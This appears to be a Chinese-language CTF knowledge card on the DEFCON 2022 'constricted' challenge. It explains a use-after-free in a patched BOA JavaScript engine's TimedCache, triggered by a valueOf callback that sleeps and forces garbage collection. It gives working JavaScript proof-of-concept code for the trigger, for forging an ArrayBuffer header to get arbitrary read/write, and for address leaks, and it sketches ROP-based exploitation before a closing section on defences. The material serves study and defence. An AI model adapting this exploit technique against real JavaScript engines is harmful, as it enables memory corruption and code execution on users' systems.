---
id: ctf-pwn-boa-timedcache-valueof-gc-uaf-arraybuffer-fake-header
title: BOA TimedCache 过期对象 UAF：valueOf 回调中 sleep+GC 造成检查与取值 TOCTOU，ArrayBuffer 重叠伪造任意读写
type: scenario
domain: ctf
path: ctf/pwn
technique: boa-timedcache-gc-toctou-uaf
aliases:
- TimedCache UAF
- BOA 引擎 UAF
- valueOf 回调 GC
- 检查后取值 TOCTOU
- ArrayBuffer 重叠 伪造头部
- DEFCON constricted
- rust-gc mark-sweep UAF
tags:
- pwn
- uaf
- javascript-engine
- boa
- rust-gc
- toctou
- arraybuffer
- type-confusion
- ctf
- rop
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V817
  verified_at: '2026-11-15T14:26:59+08:00'
  notes: 已对照原文与截图核对：TimedCache/TimeCachedValue(expire u128+JsObject)、Trace 仅未过期时 mark、set/get 语义与 calculate_expire 触发 valueOf、sleep(2000)+collectGarbage 的检查后取值 TOCTOU、单个 {} 0x150 字节与 ArrayBuffer Header/Data 分别复用 inner/outer、DataView 伪造头建立任意读写、code_addr 偏移减去 0x11c9db0、onegadget 不满足改栈喷+ROP(img08 重叠证据) 均与原文一致；已补注原文 set64(view,17*8,method_addr_arr1) 一行（原文未定义该变量，疑为 method_addr 笔误），PoC 其余与原文一致。CTF 题无受影响版本。dedup 除自比对均 new（QuickJS OP_put_var UAF 等不同链），dup-scan 无涉及 pair。未复跑
---

## 一句话结论

Rust JavaScript 引擎 BOA 的补丁新增 `TimedCache`（`OrderedMap<TimeCachedValue>`，配合 rust-gc 的 mark-sweep）：`get(key, lifetime)` 先检查对象是否过期，再调用 `calculate_expire(lifetime)` 触发攻击者对象的 `valueOf` 回调；回调里 sleep 到对象过期并调用 `console.collectGarbage()` 释放对象，`get()` 返回时便拿到已释放的 Object 指针（UAF）。用同尺寸 `ArrayBuffer` 在回调中占位与释放对象重叠，再伪造 ArrayBuffer 头即可获得任意地址读写，泄漏代码/栈/libc 后栈喷 + ROP 拿 shell。

## 原理

- 补丁结构：`TimeCachedValue { expire: u128, data: JsObject }`，其 `Trace` 仅在 `!is_expired()` 时 `mark(&data)`；过期对象不会被标记，mark-sweep 的 sweep 阶段会释放它，但 `OrderedMap` 中的条目不会被删除——留下悬空引用。
- 正常 `get()` 会先 `check_is_not_expired`，过期则返回 `undefined`，看似安全；但若传入 `lifetime` 参数，代码在检查之后调用 `calculate_expire(new_lifetime, context)`，该函数会对 `lifetime` 做数值转换，从而触发攻击者对象的 `valueOf()` 回调。
- TOCTOU：`valueOf` 回调内 `console.sleep(2000)` 等到原始对象过期，`console.collectGarbage()` 强制 GC 释放它，然后返回任意值；`get()` 继续执行到 `cache.get_mut(key)`，返回 `TimeCachedValue.data`——此时已是被释放的 `JsObject` 指针。
- 堆布局：测试中单个 `{}` 占 0x150 字节；`tc.set("first", {1:{}}, 1000)` 释放时有两个 0x150 块。回调里 `new ArrayBuffer(0x150)` 会分配 0x150 的 Header 与 0x150 的 Data：Header 落在 inner 对象内存，Data 落在 outer 对象内存；ArrayBuffer Data 内容可控，因此 outer 对象内存可被伪造。
- 任意读写：把 UAF 得到的 Object 内存通过 DataView 伪造为 ArrayBuffer Header（写入指向目标地址的 `Array Buffer Data` 指针与 0x300 长度等字段），`new DataView(freed_obj)` 即得到指向任意地址的视图；读 GOT 泄漏 libc、读栈泄漏返回地址。
- 收尾：Ubuntu 20.04 下 onegadget 条件苛刻，改用已泄漏的栈地址在 `__libc_start_main` 返回地址附近喷射大量 `ret` 作为 NOP 滑梯，程序正常退出经过时执行 ROP。
- 前提：题目提供 `console.sleep`/`console.collectGarbage`/`console.debug` 等调试接口，且 JS 可创建 `ArrayBuffer`/`DataView`；攻击者能提交 JS 脚本。

## 触发条件

- 引擎实现了带到期时间的缓存，且过期条目不被移除（或 Trace 按时间决定是否 mark）。
- `get` 在过期检查之后还有可能执行用户回调（如对 lifetime 参数做 `valueOf`），形成检查与取值之间的窗口。
- GC 可被脚本主动触发（`collectGarbage`），或能自然等到 GC 时机。
- 可分配与释放对象同尺寸、内容可控的对象（ArrayBuffer/DataView）用于占位与伪造。

## 利用步骤

1. 分析补丁：确认 `TimedCache` 的 set/get 语义、`Trace` 的 mark 条件与 GC 算法（mark-sweep），定位 `get` 中检查与取值之间的回调点。
2. 构造 UAF：`fake_expire_time.valueOf` 内 `console.sleep(2000)`（超过 set 的 1000ms）+ `console.collectGarbage()`，用 `tc.get("first", fake_expire_time)` 触发。
3. 堆风水：把被释放对象换成 `{1:{}}`（两个 0x150 块），在 valueOf 回调中 `overlap = new ArrayBuffer(0x150)`，使 Header/Data 分别复用 inner/outer 块；用 `console.debug` 对比地址确认重叠。
4. 伪造头部：用 `DataView(overlap)` 写 `Array Buffer Data` 指针（目标地址）与长度字段，再 `new DataView(freed_obj)` 得到任意地址读写。
5. 泄漏：读 GOT 得 libc 基址，读栈得返回地址与程序基址（`code_addr = get64(view_anywhere, 0x10+0x80) - 0x11c9db0`）。
6. ROP：在栈上 `__libc_start_main` 返回地址附近喷 `ret`，写入 ROP 链，程序退出/`collectGarbage()` 触发执行。

## PoC

```javascript
// 触发 UAF
var overlap;
var fake_expire_time = { 1: 2 };
fake_expire_time.valueOf = function () {
  console.sleep(2000);
  console.collectGarbage();
  overlap = new ArrayBuffer(0x150);
  return -1;
};
var tc = new TimedCache();
tc.set("first", { 1: {} }, 1000);
var info_first = console.debug(tc.get("first"));
console.log(info_first);
var freed_obj = tc.get("first", fake_expire_time);
```

```javascript
// 伪造 ArrayBuffer Header，建立任意读写（字段偏移来自调试得到的对象布局）
var view = new DataView(overlap);
var addr_first = BigInt(info_first.substring(32, 46)) - 0x28n;
function set64(view, idx, value) { view.setBigUint64(idx, value, true); }
var leak_addr = addr_first + 0x100n;
set64(view, 0x28, leak_addr + 2n);     // Array Buffer Data 指针
set64(view, 6 * 8, leak_addr);         // 若干长度/边界字段
set64(view, 7 * 8, 0x300n);
set64(view, 8 * 8, 0x300n);
set64(view, 9 * 8, 0x300n);
set64(view, 10 * 8, 0x301n);
set64(view, 14 * 8, leak_addr);
set64(view, 15 * 8, 0x300n);
set64(view, 16 * 8, 0x300n);
// 原文此处还有 set64(view, 17 * 8, method_addr_arr1); // method 字段（原文未定义 method_addr_arr1，疑为 method_addr 笔误）
var view_anywhere = new DataView(freed_obj);
function get64(view, idx) { return view.getBigUint64(idx, true); }
var code_addr = get64(view_anywhere, 0x10 + 0x80) - 0x11c9db0n;
var stack_addr = get64(view_anywhere, 0x60 + 0x80);
```

说明：本题为 DEFCON Qualifier 2022 constricted（BOA + 自定义 TimedCache 补丁），截图验证了对象与 ArrayBuffer Data 的地址重叠；ROP 细节依赖题目环境。未在本机复跑。

## 变体与关联

- 同类「JS 引擎补丁引入 UAF → 任意读写 → 命令执行」见 [[binary-pwn-heap-quickjs-put-var-double-pop-uaf-jsruntime-hijack]]：该卡是 QuickJS `OP_put_var` 异常路径重复释放；本卡是 BOA `TimedCache` 的过期检查/取值 TOCTOU 与 GC 时机，引擎与漏洞点不同。
- 检查后取值（TOCTOU）类 UAF 的通用模式：在检查与使用之间通过用户回调释放对象，参考 [[binary-pwn-heap-uaf-function-pointer-hijack]] 的释放后复用思路。
- 任意读写后的收尾：[[binary-pwn-libc-got-plt-hijack-full-relro-bypass]]（GOT/PLT 劫持）、[[binary-pwn-fini-array-hijack-bss-shellcode]]（fini_array）；本卡因 onegadget 不满足改用栈喷 + ROP。
- 边界：无 `valueOf` 回调时机、GC 不可主动触发、过期对象被及时移除或 `Trace` 无条件 mark 时，UAF 不成立。

## 检测与防御

- 引擎实现：GC 缓存/弱引用结构在对象过期后及时移除条目；Trace 无条件标记存活引用，避免按时间决定 mark；在可能触发用户回调的取数操作前后重新检查对象状态（或先取值再检查）。
- 调试接口：`sleep`/`collectGarbage` 等会制造时间窗口的接口不应暴露给不可信脚本；生产引擎禁用调试控制台。
- 检测：脚本频繁调用 GC、`valueOf` 内长时间阻塞后立即 GC、大量同尺寸 ArrayBuffer 分配与调试接口调用；崩溃地址落在 GC 释放区或伪造对象区。
